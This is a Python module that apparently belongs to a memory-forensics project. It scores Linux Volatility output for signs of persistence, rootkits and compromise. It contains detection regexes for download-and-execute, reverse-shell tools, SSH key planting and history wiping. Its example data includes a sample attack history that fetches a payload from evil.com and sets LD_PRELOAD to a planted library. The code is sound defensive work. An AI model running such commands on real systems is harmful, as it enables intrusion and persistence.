#!/usr/bin/env python3
"""Behavioral feature extraction module for MemPersist project.

This module extracts 15 behavioral features from parsed Volatility output
for detecting malicious behavior patterns, persistence mechanisms, and
indicators of compromise.
"""

import logging
import re
import math
from collections import Counter
from typing import Dict, List, Set, Optional, Any, Tuple
from datetime import datetime, timedelta

# Configure logging
logger = logging.getLogger(__name__)


class BehavioralFeatureExtractor:
    """Extracts behavioral features from parsed Volatility data.
    
    This class computes 15 behavioral features used for detecting
    suspicious activities, persistence mechanisms, and indicators
    of compromise in memory dumps.
    """
    
    # Suspicious bash command patterns
    SUSPICIOUS_COMMAND_PATTERNS = [
        # Persistence mechanisms
        r"systemctl\s+enable",
        r"systemctl\s+start\s+\w+\.service",
        r"crontab\s+-[el]",
        r"echo\s+.*>>\s*~?/?(\.bashrc|\.profile|\.bash_profile)",
        
        # Module loading
        r"insmod\s+",
        r"modprobe\s+",
        
        # Download and execute
        r"curl\s+.*\|\s*(bash|sh)",
        r"wget\s+.*-O\s*/tmp/",
        r"curl\s+.*-o\s*/tmp/",
        
        # Privilege escalation
        r"chmod\s+\+x\s+/tmp/",
        r"chmod\s+4777\s+",
        r"sudo\s+.*\(root\)",
        
        # Background execution
        r"nohup\s+.*&",
        r"disown\s+",
        
        # Library hijacking
        r"LD_PRELOAD=",
        r"LD_LIBRARY_PATH=",
        
        # SSH key manipulation
        r"ssh-keygen\s+",
        r"cat\s+.*>>\s*.*authorized_keys",
        r"echo\s+.*>>\s*.*authorized_keys",
        
        # Encoding/decoding
        r"base64\s+--decode",
        r"openssl\s+enc",
        r"xxd\s+-r",
        
        # Python in-memory execution
        r"python.*-c\s+['\"]import",
        r"python.*-c\s+['\"]exec",
        
        # History manipulation
        r"history\s+-c",
        r"unset\s+HISTFILE",
        r"export\s+HISTSIZE=0",
        
        # Network connections
        r"nc\s+-[lv]",
        r"netcat\s+",
        r"socat\s+",
        r"nmap\s+",
        
        # File manipulation
        r"dd\s+if=/dev/zero",
        r"dd\s+if=/dev/urandom",
        r"cat\s+/dev/",
        
        # Process hiding
        r"mount\s+-o\s+bind",
        r"mount\s+--bind",
        r"unshare\s+",
    ]
    
    # Unusual environment variable patterns
    UNUSUAL_ENV_PATTERNS = {
        'name': [
            r'PAYLOAD', r'SHELL', r'BACKDOOR', r'EXPLOIT',
            r'INJECT', r'ROOTKIT', r'EVIL', r'MALWARE',
            r'BINDSHELL', r'REVSHELL', r'BEACON'
        ],
        'value': [
            r'/tmp/', r'/dev/shm/', r'/var/tmp/', r'/home/',
            r'/root/', r'\./\.', r'base64', r'encoded'
        ]
    }
    
    # Known safe SUID binaries
    KNOWN_SAFE_SUID = {
        '/usr/bin/sudo', '/usr/bin/passwd', '/usr/bin/su',
        '/usr/bin/gpasswd', '/usr/bin/newgrp', '/usr/bin/chsh',
        '/usr/bin/chfn', '/usr/bin/mount', '/usr/bin/umount',
        '/usr/bin/pkexec', '/usr/bin/crontab', '/usr/bin/at',
        '/usr/sbin/exim4', '/usr/bin/expiry', '/usr/bin/chage',
        '/bin/su', '/bin/mount', '/bin/umount', '/bin/ping',
        '/bin/ping6', '/bin/fusermount', '/sbin/mount.ntfs'
    }
    
    # Standard system binary paths
    SYSTEM_BINARY_PATHS = [
        '/usr/bin/', '/usr/sbin/', '/bin/', '/sbin/',
        '/usr/local/bin/', '/usr/local/sbin/'
    ]
    
    # Rootkit signature patterns from process data
    ROOTKIT_INDICATORS = [
        'hidden_process', 'kernel_module_hook', 'syscall_hook',
        'idt_hook', 'exception_table_hook', 'network_hook'
    ]
    
    def __init__(self, current_time: Optional[datetime] = None):
        """Initialize the behavioral feature extractor.
        
        Args:
            current_time: Reference time for recent activity detection.
                         If None, uses current system time.
        """
        self.current_time = current_time or datetime.now()
        self._compile_patterns()
        logger.debug(f"BehavioralFeatureExtractor initialized")
    
    def _compile_patterns(self):
        """Compile regex patterns for efficient matching."""
        self.suspicious_command_patterns = [
            re.compile(p, re.IGNORECASE) for p in self.SUSPICIOUS_COMMAND_PATTERNS
        ]
        self.unusual_name_patterns = [
            re.compile(p, re.IGNORECASE) for p in self.UNUSUAL_ENV_PATTERNS['name']
        ]
        self.unusual_value_patterns = [
            re.compile(p, re.IGNORECASE) for p in self.UNUSUAL_ENV_PATTERNS['value']
        ]
    
    def extract(self, parsed_data: Dict[str, Any]) -> Dict[str, float]:
        """Extract all 15 behavioral features from parsed Volatility data.
        
        Args:
            parsed_data: Dictionary containing parsed Volatility data from
                        parse_outputs.py. Expected to have keys:
                        'bash_history', 'process_aux', 'file_access',
                        'processes', 'afinfo_anomalies', 'syscall_anomalies'
        
        Returns:
            Dict[str, float]: Dictionary mapping feature names to computed values.
                             All features are numeric (int or float).
        """
        # Initialize features dictionary with defaults
        features = {
            'bash_history_length': 0,
            'bash_history_suspicious_commands': 0,
            'ld_preload_env_detected': 0,
            'ld_library_path_modified': 0,
            'suid_binary_count': 0,
            'scheduled_task_exists': 0,
            'systemd_user_service_count': 0,
            'systemd_service_recent_start': 0,
            'ssh_agent_forwarding_detected': 0,
            'environment_variable_count_avg': 0.0,
            'unusual_environment_variable_count': 0,
            'shell_history_gaps': 0,
            'recently_modified_binary_count': 0,
            'rootkit_signature_count': 0,
            'boot_time_anomaly': 0
        }
        
        try:
            # Extract data components
            bash_history = parsed_data.get('bash_history', [])
            process_aux = parsed_data.get('process_aux', [])
            file_access = parsed_data.get('file_access', [])
            processes = parsed_data.get('processes', [])
            afinfo_anomalies = parsed_data.get('afinfo_anomalies', [])
            syscall_anomalies = parsed_data.get('syscall_anomalies', [])
            
            # Features 1-2: Bash history analysis
            if bash_history:
                features['bash_history_length'] = len(bash_history)
                features['bash_history_suspicious_commands'] = self._analyze_bash_history(bash_history)
            
            # Features 3-5: Environment and process analysis
            env_stats = self._analyze_process_environments(process_aux)
            features['ld_preload_env_detected'] = env_stats['ld_preload_detected']
            features['ld_library_path_modified'] = env_stats['ld_library_path_modified']
            features['unusual_environment_variable_count'] = env_stats['unusual_env_count']
            features['environment_variable_count_avg'] = env_stats['avg_env_count']
            
            # Feature 6: Scheduled tasks
            features['scheduled_task_exists'] = self._detect_scheduled_tasks(
                processes, file_access
            )
            
            # Features 7-8: Systemd analysis
            systemd_stats = self._analyze_systemd_services(processes, file_access)
            features['systemd_user_service_count'] = systemd_stats['user_service_count']
            features['systemd_service_recent_start'] = systemd_stats['recent_start']
            
            # Feature 9: SSH agent forwarding
            features['ssh_agent_forwarding_detected'] = self._detect_ssh_agent_forwarding(
                process_aux
            )
            
            # Feature 10: Environment variable count (already computed)
            
            # Feature 11: Unusual environment variables (already computed)
            
            # Feature 12: Shell history gaps
            features['shell_history_gaps'] = self._detect_history_gaps(
                bash_history, process_aux
            )
            
            # Feature 13: Recently modified binaries
            features['recently_modified_binary_count'] = self._count_modified_binaries(
                processes, file_access
            )
            
            # Feature 14: Rootkit signatures
            features['rootkit_signature_count'] = self._count_rootkit_signatures(
                parsed_data, afinfo_anomalies, syscall_anomalies
            )
            
            # Feature 15: Boot time anomaly
            features['boot_time_anomaly'] = self._detect_boot_time_anomaly(
                processes, file_access
            )
            
            logger.debug(f"Extracted {len([v for v in features.values() if v > 0])} non-zero features")
            
        except Exception as e:
            logger.error(f"Error extracting behavioral features: {e}", exc_info=True)
        
        return features
    
    # =========================================================================
    # Feature Computation Methods
    # =========================================================================
    
    def _analyze_bash_history(self, bash_history: List[Dict]) -> int:
        """Analyze bash history for suspicious commands.
        
        Args:
            bash_history: List of bash command dictionaries
            
        Returns:
            int: Count of suspicious commands
        """
        suspicious_count = 0
        
        for entry in bash_history:
            command = entry.get('command', '')
            if not command:
                continue
            
            if self._matches_suspicious_command(command):
                suspicious_count += 1
                logger.debug(f"Suspicious bash command: {command}")
        
        return suspicious_count
    
    def _analyze_process_environments(self, process_aux: List[Dict]) -> Dict[str, Any]:
        """Analyze process environments for suspicious indicators.
        
        Args:
            process_aux: List of process auxiliary info
            
        Returns:
            Dict: Environment analysis results
        """
        stats = {
            'ld_preload_detected': 0,
            'ld_library_path_modified': 0,
            'unusual_env_count': 0,
            'total_env_count': 0,
            'processes_with_env': 0
        }
        
        for proc in process_aux:
            cmdline = proc.get('cmdline', '')
            pid = proc.get('pid')
            
            if not cmdline:
                continue
            
            # Extract environment variables
            env_vars = self._extract_env_vars(cmdline)
            
            if env_vars:
                stats['processes_with_env'] += 1
                stats['total_env_count'] += len(env_vars)
                
                # Check for LD_PRELOAD
                if 'LD_PRELOAD' in env_vars:
                    stats['ld_preload_detected'] = 1
                    logger.debug(f"LD_PRELOAD detected in PID {pid}: {env_vars['LD_PRELOAD']}")
                
                # Check for LD_LIBRARY_PATH modifications
                if 'LD_LIBRARY_PATH' in env_vars:
                    lib_path = env_vars['LD_LIBRARY_PATH']
                    if any(path in lib_path for path in ['/tmp', '/dev/shm', '/home']):
                        stats['ld_library_path_modified'] = 1
                        logger.debug(f"LD_LIBRARY_PATH modified in PID {pid}: {lib_path}")
                
                # Check for unusual environment variables
                for key, value in env_vars.items():
                    if self._is_unusual_env_var(key, value):
                        stats['unusual_env_count'] += 1
                        logger.debug(f"Unusual env var in PID {pid}: {key}={value[:50]}")
        
        # Calculate average environment variable count
        if stats['processes_with_env'] > 0:
            stats['avg_env_count'] = stats['total_env_count'] / stats['processes_with_env']
        else:
            stats['avg_env_count'] = 0.0
        
        return stats
    
    def _detect_scheduled_tasks(self, processes: List[Dict], file_access: List[Dict]) -> int:
        """Detect presence of scheduled tasks.
        
        Args:
            processes: List of processes
            file_access: List of file access events
            
        Returns:
            int: 1 if scheduled tasks detected, 0 otherwise
        """
        # Check for cron processes
        for proc in processes:
            name = proc.get('name', '').lower()
            if name in ('cron', 'crond', 'atd', 'anacron'):
                logger.debug(f"Cron process detected: {name}")
                return 1
        
        # Check for cron-related files
        for file_info in file_access:
            path = file_info.get('file_path', '')
            if any(pattern in path for pattern in ['/cron', '/crontab', '/at.']):
                logger.debug(f"Cron file accessed: {path}")
                return 1
        
        return 0
    
    def _analyze_systemd_services(self, processes: List[Dict], file_access: List[Dict]) -> Dict[str, Any]:
        """Analyze systemd services for user services and recent starts.
        
        Args:
            processes: List of processes
            file_access: List of file access events
            
        Returns:
            Dict: Systemd analysis results
        """
        stats = {
            'user_service_count': 0,
            'recent_start': 0
        }
        
        # Check for user systemd services
        for proc in processes:
            name = proc.get('name', '')
            cmdline = str(proc.get('cmdline', '')).lower()
            
            if 'systemd' in name.lower():
                # Check for --user flag
                if '--user' in cmdline:
                    stats['user_service_count'] += 1
                    logger.debug(f"Systemd user service: {name}")
                
                # Check for recent start
                create_time = proc.get('create_time')
                if create_time:
                    age = self._calculate_process_age(create_time)
                    if age is not None and age < 3600:  # Less than 1 hour
                        stats['recent_start'] = 1
                        logger.debug(f"Recent systemd start: {name}")
        
        # Check for user systemd unit files
        for file_info in file_access:
            path = file_info.get('file_path', '')
            if '/.config/systemd/user/' in path and path.endswith('.service'):
                stats['user_service_count'] += 1
                logger.debug(f"User systemd unit file: {path}")
        
        return stats
    
    def _detect_ssh_agent_forwarding(self, process_aux: List[Dict]) -> int:
        """Detect SSH agent forwarding.
        
        Args:
            process_aux: List of process auxiliary info
            
        Returns:
            int: 1 if SSH agent forwarding detected, 0 otherwise
        """
        ssh_agent_pids = set()
        
        # First, identify ssh-agent processes
        for proc in process_aux:
            name = proc.get('name', '').lower()
            cmdline = proc.get('cmdline', '')
            pid = proc.get('pid')
            
            if 'ssh-agent' in name:
                ssh_agent_pids.add(pid)
                continue
            
            # Check for SSH_AUTH_SOCK in environment
            if 'SSH_AUTH_SOCK' in cmdline:
                env_vars = self._extract_env_vars(cmdline)
                if 'SSH_AUTH_SOCK' in env_vars:
                    # If this process is not the ssh-agent itself
                    if pid not in ssh_agent_pids:
                        logger.debug(f"SSH agent forwarding detected in PID {pid}")
                        return 1
        
        return 0
    
    def _detect_history_gaps(self, bash_history: List[Dict], process_aux: List[Dict]) -> int:
        """Detect suspicious gaps in bash history.
        
        Args:
            bash_history: List of bash command dictionaries
            process_aux: List of process auxiliary info
            
        Returns:
            int: 1 if history gaps detected, 0 otherwise
        """
        # Check if history is empty (may have been cleared)
        if len(bash_history) == 0:
            # But only suspicious if there are bash processes
            for proc in process_aux:
                name = proc.get('name', '').lower()
                if name in ('bash', 'sh', 'zsh'):
                    logger.debug("Empty bash history with active shell process")
                    return 1
        
        # Check for history clearing commands in history
        for entry in bash_history:
            command = entry.get('command', '').lower()
            if 'history -c' in command or 'unset histfile' in command:
                logger.debug(f"History clearing command: {command}")
                return 1
        
        # Check for active processes trying to hide history
        for proc in process_aux:
            cmdline = proc.get('cmdline', '').lower()
            if 'unset histfile' in cmdline or 'export histsize=0' in cmdline:
                logger.debug(f"History hiding in process: {cmdline[:100]}")
                return 1
        
        return 0
    
    def _count_modified_binaries(self, processes: List[Dict], file_access: List[Dict]) -> int:
        """Count recently modified system binaries.
        
        Args:
            processes: List of processes
            file_access: List of file access events
            
        Returns:
            int: Count of modified system binaries
        """
        modified_binaries = set()
        
        # Get set of running binaries
        running_binaries = set()
        for proc in processes:
            exe_path = proc.get('exe_path', '')
            if self._is_system_binary(exe_path):
                running_binaries.add(exe_path)
        
        # Check for write access to these binaries
        for file_info in file_access:
            path = file_info.get('file_path', '')
            access_mode = file_info.get('access_mode', '').lower()
            
            if path in running_binaries and self._is_write_access(access_mode):
                modified_binaries.add(path)
                logger.debug(f"Modified system binary: {path}")
        
        return len(modified_binaries)
    
    def _count_rootkit_signatures(self, parsed_data: Dict, afinfo_anomalies: List,
                                  syscall_anomalies: List) -> int:
        """Count rootkit signatures from various sources.
        
        Args:
            parsed_data: Complete parsed data
            afinfo_anomalies: Anomalies from afinfo check
            syscall_anomalies: Anomalies from syscall check
            
        Returns:
            int: Total rootkit signature count
        """
        count = 0
        
        # Count afinfo anomalies
        count += len(afinfo_anomalies)
        
        # Count syscall anomalies
        count += len(syscall_anomalies)
        
        # Check for hidden processes if available
        if 'hidden_process_count' in parsed_data:
            count += parsed_data.get('hidden_process_count', 0)
        
        # Check for other rootkit indicators in process data
        processes = parsed_data.get('processes', [])
        for proc in processes:
            name = proc.get('name', '').lower()
            # Look for known rootkit process names
            if any(indicator in name for indicator in ['rootkit', 'hidden', 'stealth']):
                count += 1
                logger.debug(f"Rootkit process name: {name}")
        
        logger.debug(f"Rootkit signature count: {count}")
        return count
    
    def _detect_boot_time_anomaly(self, processes: List[Dict], file_access: List[Dict]) -> int:
        """Detect boot-time anomalies like GRUB modifications.
        
        Args:
            processes: List of processes
            file_access: List of file access events
            
        Returns:
            int: 1 if boot anomaly detected, 0 otherwise
        """
        # Check for kernel command line modifications
        for proc in processes:
            name = proc.get('name', '').lower()
            cmdline = proc.get('cmdline', '').lower()
            
            # Check for init= in kernel parameters
            if 'init=' in cmdline and 'grub' in name:
                logger.debug(f"GRUB modification detected: {cmdline[:100]}")
                return 1
        
        # Check for GRUB configuration file access
        for file_info in file_access:
            path = file_info.get('file_path', '')
            access_mode = file_info.get('access_mode', '').lower()
            
            if '/boot/grub/grub.cfg' in path and self._is_write_access(access_mode):
                logger.debug(f"GRUB config write access: {path}")
                return 1
            
            if '/boot/grub/custom.cfg' in path:
                logger.debug(f"GRUB custom config accessed: {path}")
                return 1
        
        return 0
    
    # =========================================================================
    # Helper Methods
    # =========================================================================
    
    def _matches_suspicious_command(self, command: str) -> bool:
        """Check if command matches any suspicious pattern.
        
        Args:
            command: Command string to check
            
        Returns:
            bool: True if suspicious
        """
        if not command:
            return False
        
        for pattern in self.suspicious_command_patterns:
            if pattern.search(command):
                return True
        
        return False
    
    def _is_unusual_env_var(self, key: str, value: str) -> bool:
        """Check if environment variable is unusual/suspicious.
        
        Args:
            key: Environment variable name
            value: Environment variable value
            
        Returns:
            bool: True if unusual
        """
        key_upper = key.upper()
        
        # Check unusual variable names
        for pattern in self.unusual_name_patterns:
            if pattern.search(key_upper):
                return True
        
        # Check suspicious values
        for pattern in self.unusual_value_patterns:
            if pattern.search(value):
                return True
        
        # Check LD_PRELOAD/LD_LIBRARY_PATH pointing to suspicious locations
        if key_upper in ('LD_PRELOAD', 'LD_LIBRARY_PATH'):
            if any(path in value for path in ['/tmp/', '/dev/shm/', '/home/']):
                return True
        
        return False
    
    def _extract_env_vars(self, cmdline: str) -> Dict[str, str]:
        """Extract environment variables from command line.
        
        Args:
            cmdline: Command line string
            
        Returns:
            Dict[str, str]: Dictionary of environment variables
        """
        env_vars = {}
        
        if not cmdline:
            return env_vars
        
        # Environment variables often appear as KEY=VALUE before the command
        # Split by spaces and look for KEY=value patterns
        parts = cmdline.split()
        
        for part in parts:
            if '=' in part and not part.startswith('-'):
                # Potential environment variable
                try:
                    key, value = part.split('=', 1)
                    # Basic validation - key should be uppercase and alphanumeric
                    if key.isupper() and key.isalnum():
                        env_vars[key] = value
                except ValueError:
                    continue
        
        return env_vars
    
    def _is_system_binary(self, path: str) -> bool:
        """Check if path is a system binary path.
        
        Args:
            path: File path
            
        Returns:
            bool: True if system binary
        """
        if not path:
            return False
        
        for sys_path in self.SYSTEM_BINARY_PATHS:
            if path.startswith(sys_path):
                return True
        
        return False
    
    def _is_write_access(self, access_mode: str) -> bool:
        """Check if access mode indicates write operation.
        
        Args:
            access_mode: Access mode string
            
        Returns:
            bool: True if write access
        """
        access_lower = access_mode.lower()
        return 'w' in access_lower or 'write' in access_lower
    
    def _calculate_process_age(self, create_time: Any) -> Optional[float]:
        """Calculate process age in seconds.
        
        Args:
            create_time: Process creation time
            
        Returns:
            Optional[float]: Age in seconds, None if can't calculate
        """
        if not create_time:
            return None
        
        try:
            if isinstance(create_time, str):
                proc_time = datetime.fromisoformat(create_time.replace('Z', '+00:00'))
            else:
                proc_time = datetime.fromtimestamp(float(create_time))
            
            return (self.current_time - proc_time).total_seconds()
        except (ValueError, TypeError) as e:
            logger.debug(f"Could not parse process time: {create_time} - {e}")
            return None
    
    # =========================================================================
    # Public Helper Methods
    # =========================================================================
    
    def get_behavioral_summary(self, parsed_data: Dict[str, Any]) -> Dict[str, Any]:
        """Generate a summary of behavioral indicators.
        
        Args:
            parsed_data: Parsed volatility data
            
        Returns:
            Dict: Summary of behavioral indicators
        """
        features = self.extract(parsed_data)
        
        # Categorize findings
        summary = {
            'persistence_indicators': [],
            'execution_indicators': [],
            'defense_evasion': [],
            'credential_access': [],
            'collection': [],
            'c2_indicators': []
        }
        
        # Persistence indicators
        if features['systemd_user_service_count'] > 0:
            summary['persistence_indicators'].append('systemd_user_services')
        if features['scheduled_task_exists']:
            summary['persistence_indicators'].append('scheduled_tasks')
        if features['bash_history_suspicious_commands'] > 0:
            summary['persistence_indicators'].append('suspicious_persistence_commands')
        
        # Execution indicators
        if features['ld_preload_env_detected']:
            summary['execution_indicators'].append('ld_preload')
        if features['suid_binary_count'] > 0:
            summary['execution_indicators'].append(f'suid_binaries:{features["suid_binary_count"]}')
        
        # Defense evasion
        if features['shell_history_gaps']:
            summary['defense_evasion'].append('history_cleared')
        if features['rootkit_signature_count'] > 0:
            summary['defense_evasion'].append(f'rootkit_signatures:{features["rootkit_signature_count"]}')
        if features['unusual_environment_variable_count'] > 0:
            summary['defense_evasion'].append('unusual_env_vars')
        
        # Credential access
        if features['ssh_agent_forwarding_detected']:
            summary['credential_access'].append('ssh_agent_forwarding')
        
        # C2 indicators
        if features['systemd_service_recent_start']:
            summary['c2_indicators'].append('recent_service_start')
        
        # Boot/rootkit indicators
        if features['boot_time_anomaly']:
            summary['defense_evasion'].append('boot_anomaly')
        
        return {
            'feature_summary': features,
            'categorized_indicators': summary,
            'total_indicators': sum(len(v) for v in summary.values())
        }


# =============================================================================
# Standalone usage example
# =============================================================================

def example_usage():
    """Example of how to use the BehavioralFeatureExtractor."""
    
    # Sample data
    sample_bash_history = [
        {'pid': 1234, 'command': 'ls -la', 'timestamp': '2024-01-01 10:00:00'},
        {'pid': 1234, 'command': 'cd /tmp', 'timestamp': '2024-01-01 10:01:00'},
        {'pid': 1234, 'command': 'wget http://evil.com/payload.sh -O /tmp/payload.sh', 'timestamp': '2024-01-01 10:02:00'},
        {'pid': 1234, 'command': 'chmod +x /tmp/payload.sh', 'timestamp': '2024-01-01 10:03:00'},
        {'pid': 1234, 'command': 'LD_PRELOAD=/tmp/evil.so ./program', 'timestamp': '2024-01-01 10:04:00'},
    ]
    
    sample_process_aux = [
        {'pid': 1234, 'name': 'bash', 'cmdline': 'bash LD_PRELOAD=/tmp/evil.so'},
        {'pid': 5678, 'name': 'systemd', 'cmdline': '/lib/systemd/systemd --user'},
        {'pid': 9012, 'name': 'sshd', 'cmdline': 'sshd: user@pts/0 SSH_AUTH_SOCK=/tmp/ssh-XXXXXX/agent.1234'},
    ]
    
    sample_file_access = [
        {'pid': 1234, 'file_path': '/etc/cron.d/evil', 'access_mode': 'w'},
        {'pid': 5678, 'file_path': '/home/user/.config/systemd/user/evil.service', 'access_mode': 'w'},
        {'pid': 9012, 'file_path': '/boot/grub/grub.cfg', 'access_mode': 'r'},
    ]
    
    sample_anomalies = [
        {'type': 'afinfo_hook', 'description': 'Network hook detected'},
        {'type': 'syscall_hook', 'description': 'Syscall table modified'},
    ]
    
    sample_parsed_data = {
        'bash_history': sample_bash_history,
        'process_aux': sample_process_aux,
        'file_access': sample_file_access,
        'processes': sample_process_aux,
        'afinfo_anomalies': sample_anomalies,
        'syscall_anomalies': sample_anomalies
    }
    
    # Initialize extractor
    extractor = BehavioralFeatureExtractor()
    
    # Extract features
    features = extractor.extract(sample_parsed_data)
    
    print("Behavioral Features Extracted:")
    print("-" * 40)
    for name, value in features.items():
        print(f"{name:40}: {value}")
    
    # Get behavioral summary
    summary = extractor.get_behavioral_summary(sample_parsed_data)
    
    print("\nBehavioral Summary:")
    print("-" * 40)
    for category, indicators in summary['categorized_indicators'].items():
        if indicators:
            print(f"\n{category.upper()}:")
            for indicator in indicators:
                print(f"  • {indicator}")
    
    print(f"\nTotal Indicators: {summary['total_indicators']}")


if __name__ == "__main__":
    # Configure logging for standalone execution
    logging.basicConfig(level=logging.INFO)
    example_usage()